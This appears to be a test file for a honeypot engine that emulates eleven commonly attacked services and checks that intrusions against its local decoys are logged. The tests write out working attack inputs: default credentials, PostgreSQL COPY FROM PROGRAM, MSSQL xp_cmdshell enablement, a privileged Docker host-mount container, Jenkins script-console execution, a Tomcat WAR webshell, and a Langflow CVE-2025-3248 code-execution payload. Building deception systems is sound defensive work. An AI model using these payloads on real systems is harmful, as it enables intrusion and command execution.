// The top-targeted services (2025-2026) as decoys, behind the real antex-engine (support/lab.ts):
// PostgreSQL, MySQL, MSSQL, SMB, RDP, Elasticsearch, S3/MinIO, Docker API, Jenkins, Tomcat Manager,
// Langflow. Each in both modes: observe refuses like a locked server, deceive engages from the world.
// Real clients where the workstation has them (curl SigV4 for S3, .NET SqlClient for TDS); spec-following
// clients (support/clients.ts) for the rest.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { execFile, spawnSync } from "node:child_process";
import { X509Certificate, createHash, createHmac } from "node:crypto";
import { existsSync } from "node:fs";
import { startLab, type Lab } from "./support/lab.ts";
import { Smb, avPairs, dceBind, dceShareEnum, myConnect, myQuery, pgConnect, pgExtended, pgQuery, rdpOpen, shareNames, tsErrorCode, tsReq, ntlmAuthenticate, NTLM_NEGOTIATE } from "./support/clients.ts";
import { md4 } from "../src/decoys/ntlm.ts";
import { rdpCertificate } from "../src/decoys/rdp.ts";
import { splitCommandList } from "../../engine/src/session.ts";

const KINDS = ["postgres", "mysql", "mssql", "smb", "rdp", "elasticsearch", "s3", "docker", "jenkins", "tomcat", "langflow"];
let on: Lab, off: Lab;
before(async () => { on = await startLab(KINDS, { engage: true }); off = await startLab(KINDS, { engage: false }); });
after(async () => { await on.close(); await off.close(); });
const http = (lab: Lab, kind: string, path: string, init: RequestInit = {}) => fetch(`http://127.0.0.1:${lab.ports[kind]}${path}`, { redirect: "manual", ...init });
const basic = (u: string, p: string) => ({ authorization: `Basic ${Buffer.from(`${u}:${p}`).toString("base64")}` });
const exploited = (lab: Lab, technique: string) => lab.events.some((e) => e.event === "decoy_exploit" && e.technique === technique);
// The planted database password in this client's world (seeded by the first engine call).
async function plantedDbPassword(lab: Lab): Promise<string> {
  const r = await http(lab, "langflow", "/api/v1/auto_login");
  const tok = ((await r.json()) as { access_token: string }).access_token;
  const vars = (await (await http(lab, "langflow", "/api/v1/variables/", { headers: { authorization: `Bearer ${tok}` } })).json()) as { name: string; value: string }[];
  return /:\/\/[^:]+:([^@]+)@/.exec(vars.find((v) => v.name === "DATABASE_URL")!.value)![1];
}

test("helpers: MD4 test vectors (RFC 1320) and bash command lists", () => {
  assert.equal(md4(Buffer.from("")).toString("hex"), "31d6cfe0d16ae931b73c59d7e0c089c0");
  assert.equal(md4(Buffer.from("abc")).toString("hex"), "a448017aaf21d8525fc10ae87aa6729d");
  assert.equal(md4(Buffer.from("12345678901234567890123456789012345678901234567890123456789012345678901234567890")).toString("hex"), "e33b4ddc9c38f2199c3e7b164fcc0536");
  assert.deepEqual(splitCommandList(`cat /etc/hostname; id && echo 'a;b' || true`).map((p) => p.cmd), ["cat /etc/hostname", "id", "echo 'a;b'", "true"]);
});

// ---------------- PostgreSQL ----------------
test("postgres observe: password authentication failed (28P01)", async () => {
  const r = await pgConnect(off.ports.postgres, "postgres", "postgres");
  assert.equal(r.code, "28P01");
  assert.match(r.error!, /password authentication failed for user "postgres"/);
});
test("postgres deceive: weak login, catalogs and data, extended protocol, COPY FROM PROGRAM as superuser", async () => {
  assert.equal((await pgConnect(on.ports.postgres, "postgres", "Kq8#long-and-random")).code, "28P01", "random passwords fail");
  const { c, params, error } = await pgConnect(on.ports.postgres, "postgres", "postgres");
  assert.equal(error, undefined);
  assert.equal(params.server_version, "16.4 (Ubuntu 16.4-1.pgdg22.04+1)");
  assert.equal(params.is_superuser, "on");
  assert.match((await pgQuery(c, "select version()")).rows[0][0]!, /^PostgreSQL 16\.4/);
  assert.deepEqual((await pgQuery(c, "select tablename from pg_tables where schemaname = 'public'")).rows.map((r) => r[0]), ["users", "orders", "payments"]);
  assert.ok((await pgQuery(c, "select tablename from pg_tables")).rows.length > 50, "a real server lists its catalogs too");
  const users = await pgQuery(c, "select * from users limit 3");
  assert.equal(users.rows.length, 3);
  assert.ok(users.cols.includes("email"));
  const ext = await pgExtended(c, "select * from orders where id = $1 limit 2", ["7"]);
  assert.deepEqual(ext.rows.map((r) => r[0]), ["7"], "the parameter selects the row");
  assert.equal((await pgQuery(c, "drop table payments")).code, "55P03", "the extortion step fails, as on a locked table");
  const copy = await pgQuery(c, "CREATE TABLE cmd_exec(cmd_output text); COPY cmd_exec FROM PROGRAM 'id'; SELECT * FROM cmd_exec");
  assert.deepEqual(copy.tags, ["CREATE TABLE", "COPY 1", "SELECT 1"]);
  // A line of quotes, brackets or spaces must not keep the process busy.
  for (const q of ["create table x (a text); insert into x values (" + "'".repeat(5_001), "create table y (" + "(".repeat(200_000), "select " + " ".repeat(200_000) + "a"]) {
    const t = Date.now(); await pgQuery(c, q); assert.ok(Date.now() - t < 2_000, `${q.slice(0, 40)}: ${Date.now() - t} ms`);
  }
  assert.deepEqual((await pgQuery(c, "create table z (a int, b text); insert into z values (1,'a'),(2,'it''s (x)'); select * from z")).rows, [["1", "a"], ["2", "it's (x)"]]);
  assert.match(copy.rows[0][0]!, /^uid=\d+\(postgres\)/);
  assert.ok(exploited(on, "pg_copy_program"));
  c.s.destroy();
});
test("postgres deceive: the planted password from the world logs in and is a D4 honeytoken hit", async () => {
  const pw = await plantedDbPassword(on);
  const { c, error } = await pgConnect(on.ports.postgres, "svc_backup", pw);
  assert.equal(error, undefined);
  assert.ok(on.events.some((e) => e.event === "honeytoken_used" && e.via === "postgres"));
  assert.equal((await pgQuery(c, "COPY x FROM PROGRAM 'id'")).code, "42501", "COPY FROM PROGRAM needs the superuser");
  c.s.destroy();
});

// ---------------- MySQL ----------------
test("mysql: observe denies; deceive verifies the native-password scramble against weak and planted passwords", async () => {
  assert.equal((await myConnect(off.ports.mysql, "root", "root")).code, 1045);
  const bad = await myConnect(on.ports.mysql, "root", "Zq!9-not-weak");
  assert.equal(bad.code, 1045);
  assert.match(bad.error!, /Access denied for user 'root'@'127\.0\.0\.1' \(using password: YES\)/);
  const { c, version, error } = await myConnect(on.ports.mysql, "root", "root");
  assert.equal(error, undefined);
  assert.equal(version, "8.0.39-0ubuntu0.22.04.1");
  assert.deepEqual((await myQuery(c, "SELECT @@version_comment LIMIT 1")).rows, [["(Ubuntu)"]]);
  assert.ok((await myQuery(c, "SHOW DATABASES")).rows.flat().includes("prod"));
  assert.equal((await myQuery(c, "select * from users limit 2")).rows.length, 2);
  assert.equal((await myQuery(c, "DROP TABLE users")).code, 1290, "a replica is read-only, even for root");
  c.s.destroy();
  const pw = await plantedDbPassword(on);
  const planted = await myConnect(on.ports.mysql, "svc_backup", pw);
  assert.equal(planted.error, undefined, "a planted password is a candidate too");
  assert.ok(on.events.some((e) => e.event === "honeytoken_used" && e.via === "mysql"));
  planted.c.s.destroy();
});

// ---------------- MSSQL (real .NET SqlClient when PowerShell 7 is present) ----------------
// pwsh from PATH (PowerShell 7 ships System.Data.SqlClient, a real TDS client); probed by running it.
const pwsh = spawnSync("pwsh", ["-NoProfile", "-Command", "1"], { timeout: 30_000 }).status === 0 ? "pwsh" : undefined;
test("mssql: the real SqlClient walks login, xp_cmdshell enablement and execution", { skip: !pwsh && "no PowerShell 7 / SqlClient" }, async () => {
  const script = (port: number, pw: string) => `$ErrorActionPreference='Stop'; Add-Type -AssemblyName System.Data.SqlClient; $c=[System.Data.SqlClient.SqlConnection]::new('Server=127.0.0.1,${port};User ID=sa;Password=${pw};Encrypt=false;Connect Timeout=8;Pooling=false'); try { $c.Open(); foreach ($q in @("EXEC sp_configure 'show advanced options', 1; RECONFIGURE;", "EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;", "EXEC xp_cmdshell 'id'")) { $k=$c.CreateCommand(); $k.CommandText=$q; $r=$k.ExecuteReader(); while ($r.Read()) { 'ROW ' + $r.GetValue(0) }; $r.Close() } } catch { 'ERR ' + ($_.Exception.InnerException.Message ?? $_.Exception.Message) } finally { $c.Dispose() }`;
  const run = (port: number, pw: string) => new Promise<string>((res) => execFile(pwsh!, ["-NoProfile", "-Command", script(port, pw)], { timeout: 60_000 }, (_e, o) => res(String(o))));
  assert.match(await run(off.ports.mssql, "P@ssw0rd"), /ERR Login failed for user 'sa'\./);
  const out = await run(on.ports.mssql, "P@ssw0rd");
  assert.match(out, /ROW uid=\d+\(mssql\)/);
  assert.ok(exploited(on, "mssql_enable_xp_cmdshell"));
});

// ---------------- SMB ----------------
test("smb observe: NTLM logins always fail", async () => {
  const s = await Smb.open(off.ports.smb);
  assert.equal(await s.negotiate(), 0x0210);
  assert.equal((await s.login("administrator", "CORP", "Password1")).status, 0xc000006d);
  s.c.s.destroy();
});
test("smb deceive: NTLMv2 with a weak password, signed session, share enumeration, browse and read the world", async () => {
  const s = await Smb.open(on.ports.smb);
  assert.equal(await s.negotiate(), 0x0210);
  assert.equal((await s.login("backup", "CORP", "Zx-not-a-weak-one")).status, 0xc000006d, "wrong passwords fail");
  const s2 = await Smb.open(on.ports.smb);
  await s2.negotiate();
  const ch = await s2.sessionSetup(NTLM_NEGOTIATE);
  assert.equal(ch.status, 0xc0000016);
  const info = avPairs(ntlmAuthenticate(ch.token, "x", "x", "x").targetInfo);
  assert.equal(info[1], "DB-01", "NetBIOS computer name from the node");
  const a = ntlmAuthenticate(ch.token, "backup", "CORP", "Password1");
  const fin = await s2.sessionSetup(a.msg, true);
  assert.equal(fin.status, 0);
  assert.equal(fin.signed, true, "client requires signing: the final session setup is signed");
  const sig = Buffer.from(fin.raw.subarray(48, 64));
  const z = Buffer.from(fin.raw); z.fill(0, 48, 64);
  assert.ok(createHmac("sha256", a.sessionKey).update(z).digest().subarray(0, 16).equals(sig), "signed with the real NTLMv2 session key");
  s2.c.s.destroy();
  assert.equal((await s.login("backup", "CORP", "Password1")).status, 0);
  assert.equal(await s.treeConnect("\\\\db-01\\C$"), 0xc0000022, "admin shares are denied");
  assert.equal(await s.treeConnect("\\\\db-01\\IPC$"), 0);
  const pipe = await s.create("srvsvc");
  assert.equal(pipe.status, 0);
  await s.write(pipe.fid, dceBind());
  assert.equal((await s.read(pipe.fid)).data[2], 12, "bind_ack");
  await s.write(pipe.fid, dceShareEnum());
  const shares = shareNames((await s.read(pipe.fid)).data);
  assert.deepEqual(shares.filter((x) => !x.includes(" ")).slice(0, 4), ["ADMIN$", "backups", "C$", "db-exports"]);
  assert.equal(await s.treeConnect("\\\\db-01\\backups"), 0);
  const dir = await s.create("");
  const names = await s.list(dir.fid);
  const dump = names.find((n) => /^db-backup-[\d-]+\.sql$/.test(n));
  assert.ok(dump, names.join(","));
  const f = await s.create(dump!);
  const data = (await s.read(f.fid)).data.toString("utf8");
  assert.match(data, /postgres:\/\/svc_backup:/, "the same planted credential as every other service");
  assert.equal((await s.read(f.fid, 65_536, 1_000_000)).status, 0xc0000011, "END_OF_FILE past the end");
  s.c.s.destroy();
});

// ---------------- RDP ----------------
test("rdp: NLA required, NTLM challenge names the host, wrong password fails, weak password is a valid account without RDP rights", async () => {
  const legacy = await rdpOpen(on.ports.rdp, 1);
  assert.deepEqual([legacy.neg[0], legacy.neg.readUInt32LE(4)], [3, 5], "RDP_NEG_FAILURE HYBRID_REQUIRED_BY_SERVER");
  const tryLogin = async (lab: Lab, pw: string) => {
    const r = await rdpOpen(lab.ports.rdp, 3);
    assert.equal(r.neg.readUInt32LE(4), 2, "CredSSP selected");
    const cert = new X509Certificate(r.tls!.getPeerX509Certificate()!.raw);
    assert.match(cert.subject, /CN=db-01\.lab\.example\.com/);
    r.c.write(tsReq(NTLM_NEGOTIATE));
    const t2 = await r.read();
    const chal = t2.subarray(t2.indexOf("NTLMSSP\0", 0, "latin1"));
    assert.equal(avPairs(ntlmAuthenticate(chal, "x", "x", "x").targetInfo)[3], "db-01.lab.example.com");
    r.c.write(tsReq(ntlmAuthenticate(chal, "administrator", "CORP", pw).msg));
    const code = tsErrorCode(await r.read());
    r.c.s.destroy();
    return code;
  };
  assert.equal(await tryLogin(on, "Kx-long-random-9"), 0xc000006d, "STATUS_LOGON_FAILURE");
  assert.equal(await tryLogin(on, "P@ssw0rd"), 0xc000015b, "STATUS_LOGON_TYPE_NOT_GRANTED: valid password");
  assert.equal(await tryLogin(off, "P@ssw0rd"), 0xc000006d, "observe: everything fails");
  assert.ok(exploited(on, "rdp_valid_credentials"));
  const c1 = rdpCertificate("s", "n", "h"), c2 = rdpCertificate("s", "n", "h");
  assert.equal(c1.cert, c2.cert, "the certificate is stable across restarts");
  const x = new X509Certificate(c1.cert);
  assert.ok(x.verify(x.publicKey), "and correctly self-signed");
});

// ---------------- HTTP services ----------------
test("elasticsearch: 8.x security in observe; an open 7.17 cluster with world indices in deceive; deletes blocked", async () => {
  const locked = await http(off, "elasticsearch", "/");
  assert.equal(locked.status, 401);
  assert.match(locked.headers.get("www-authenticate") ?? "", /Basic realm="security"/);
  const root = (await (await http(on, "elasticsearch", "/")).json()) as { version: { number: string }; tagline: string };
  assert.deepEqual([root.version.number, root.tagline], ["7.17.24", "You Know, for Search"]);
  assert.match(await (await http(on, "elasticsearch", "/_cat/indices?v")).text(), /open +users +.* 4\d{3} /);
  const s = (await (await http(on, "elasticsearch", "/users/_search?size=2")).json()) as { hits: { total: { value: number }; hits: unknown[] } };
  assert.ok(s.hits.total.value >= 4800 && s.hits.total.value < 10000); assert.equal(s.hits.hits.length, 2);
  assert.equal((await http(on, "elasticsearch", "/users", { method: "DELETE" })).status, 403);
  assert.ok(exploited(on, "es_destructive"));
});

const curl = ["C:\\Windows\\System32\\curl.exe", "/usr/bin/curl"].find(existsSync);
test("s3 (MinIO): real SigV4 requests from curl; unknown keys refused; minioadmin and planted keys read the world; deletes hit Object Lock", { skip: !curl && "no curl" }, async () => {
  const run = (lab: Lab, user: string, path: string, method = "GET") => new Promise<string>((res) => execFile(curl!, ["-s", "-X", method, "--aws-sigv4", "aws:amz:us-east-1:s3", "--user", user, `http://127.0.0.1:${lab.ports.s3}${path}`], { timeout: 20_000 }, (_e, o) => res(String(o))));
  assert.match(await run(on, "AKIAIOSFODNN7EXAMPLE:x", "/"), /<Code>InvalidAccessKeyId<\/Code>/);
  assert.match(await run(off, "minioadmin:minioadmin", "/"), /<Code>InvalidAccessKeyId<\/Code>/, "observe: no key works");
  assert.match(await run(on, "minioadmin:minioadmin", "/"), /<Name>backups<\/Name>/);
  const list = await run(on, "minioadmin:minioadmin", "/backups?list-type=2");
  const key = /<Key>([^<]+)<\/Key>/.exec(list)![1];
  const dump = await run(on, "minioadmin:minioadmin", `/backups/${key}`);
  const aws = /offload key: (AKIA[A-Z2-7]{16})/.exec(dump)![1];
  assert.match(await run(on, `${aws}:anything`, "/"), /<Name>backups<\/Name>/, "the planted key from the dump works");
  assert.ok(on.events.some((e) => e.event === "honeytoken_used" && e.via === "s3"));
  assert.match(await run(on, "minioadmin:minioadmin", `/backups/${key}`, "DELETE"), /Object Lock/);
});

test("docker api: TLS-only in observe; open daemon in deceive; host-mount create, exec and production deletes", async () => {
  assert.equal((await http(off, "docker", "/_ping")).status, 400);
  assert.equal(await (await http(on, "docker", "/_ping")).text(), "OK");
  const ps = (await (await http(on, "docker", "/v1.43/containers/json")).json()) as { Names: string[] }[];
  assert.ok(ps.some((c) => c.Names[0] === "/ledger-db"));
  const created = (await (await http(on, "docker", "/containers/create", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ Image: "alpine", Cmd: ["cat", "/host/srv/ftp/README.txt"], HostConfig: { Binds: ["/:/host"], Privileged: true } }) })).json()) as { Id: string };
  assert.equal((await http(on, "docker", `/containers/${created.Id}/start`, { method: "POST" })).status, 204);
  const logs = Buffer.from(await (await http(on, "docker", `/containers/${created.Id}/logs?stdout=1`)).arrayBuffer());
  assert.equal(logs[0], 1, "multiplexed stdout frame");
  assert.match(logs.subarray(8).toString(), /Nightly exports/);
  assert.ok(on.events.some((e) => e.event === "decoy_exploit" && e.technique === "docker_container_create" && e.host_mount === true && e.privileged === true));
  const ex = (await (await http(on, "docker", "/containers/ledger-api/exec", { method: "POST", body: JSON.stringify({ Cmd: ["sh", "-c", "id; hostname"] }) })).json()) as { Id: string };
  const out = Buffer.from(await (await http(on, "docker", `/exec/${ex.Id}/start`, { method: "POST", body: "{}" })).arrayBuffer());
  assert.match(out.toString(), /uid=0\(root\)/);
  assert.equal((await http(on, "docker", "/containers/ledger-db", { method: "DELETE" })).status, 409);
});

test("jenkins: logins fail in observe; weak login and script console run in the world in deceive; job configs carry the planted credential", async () => {
  assert.equal((await http(off, "jenkins", "/j_spring_security_check", { method: "POST", body: "j_username=admin&j_password=admin", headers: { "content-type": "application/x-www-form-urlencoded" } })).headers.get("location"), "/loginError");
  const anon = await http(on, "jenkins", "/");
  assert.deepEqual([anon.status, anon.headers.get("x-jenkins")], [403, "2.462.3"]);
  const login = await http(on, "jenkins", "/j_spring_security_check", { method: "POST", body: "j_username=admin&j_password=admin&from=/", headers: { "content-type": "application/x-www-form-urlencoded" } });
  const cookie = (login.headers.get("set-cookie") ?? "").split(";")[0];
  assert.match(cookie, /^JSESSIONID\.[0-9a-f]{8}=[0-9a-f]+$/);
  const out = await (await http(on, "jenkins", "/scriptText", { method: "POST", headers: { cookie, "content-type": "application/x-www-form-urlencoded" }, body: "script=" + encodeURIComponent(`println "whoami".execute().text`) })).text();
  assert.equal(out.trim(), "jenkins");
  assert.ok(exploited(on, "jenkins_script_console"));
  assert.match(await (await http(on, "jenkins", "/job/nightly-db-backup/config.xml", { headers: basic("admin", "admin") })).text(), /pg_dump &quot;postgres:\/\/svc_backup:/);
});

test("tomcat manager: 401 in observe; tomcat:tomcat deploys a WAR whose webshell runs in the world", async () => {
  assert.equal((await http(off, "tomcat", "/manager/text/list", { headers: basic("tomcat", "tomcat") })).status, 401);
  const r = await http(on, "tomcat", "/manager/text/list");
  assert.equal(r.status, 401);
  assert.equal(r.headers.get("www-authenticate"), 'Basic realm="Tomcat Manager Application"');
  assert.match(await (await http(on, "tomcat", "/manager/text/deploy?path=/cmd", { method: "PUT", headers: basic("tomcat", "tomcat"), body: "PK\u0003\u0004fake" })).text(), /^OK - Deployed application at context path \[\/cmd\]/);
  assert.match(await (await http(on, "tomcat", "/cmd/cmd.jsp?cmd=id")).text(), /uid=\d+\(tomcat\)/);
  assert.ok(exploited(on, "tomcat_war_deploy") && exploited(on, "webshell_command"));
});

test("uploads: the exact bytes of a Tomcat WAR reach the sandbox hand-off, not a text copy", async () => {
  const war = Buffer.from([0x50, 0x4b, 3, 4, 0, 0xff, 0xfe, 0x80]);
  await http(on, "tomcat", "/manager/text/deploy?path=/bin1", { method: "PUT", headers: basic("tomcat", "tomcat"), body: war });
  const want = createHash("sha256").update(war).digest("hex");
  for (let i = 0; i < 100 && !on.events.some((e) => e.event === "payload_captured" && e.sha256 === want); i++) await new Promise((r) => setTimeout(r, 10));
  const e = on.events.find((x) => x.event === "payload_captured" && x.sha256 === want);
  assert.deepEqual([e?.name, e?.source, e?.bytes], ["bin1.war", "tomcat", war.length]);
});

test("langflow: patched in observe; 1.2.0 with CVE-2025-3248 in deceive (output in the exception), variables carry the planted DATABASE_URL", async () => {
  const body = JSON.stringify({ code: `@exec("raise Exception(__import__('subprocess').check_output('whoami'))")\ndef foo():\n    pass` });
  assert.equal((await http(off, "langflow", "/api/v1/validate/code", { method: "POST", headers: { "content-type": "application/json" }, body })).status, 403);
  const r = (await (await http(on, "langflow", "/api/v1/validate/code", { method: "POST", headers: { "content-type": "application/json" }, body })).json()) as { function: { errors: string[] } };
  assert.deepEqual(r.function.errors, ["b'langflow\\n'"]);
  assert.ok(exploited(on, "langflow_validate_code_rce"));
  assert.match(await plantedDbPassword(on), /^[0-9A-Za-z]{20}$/);
});
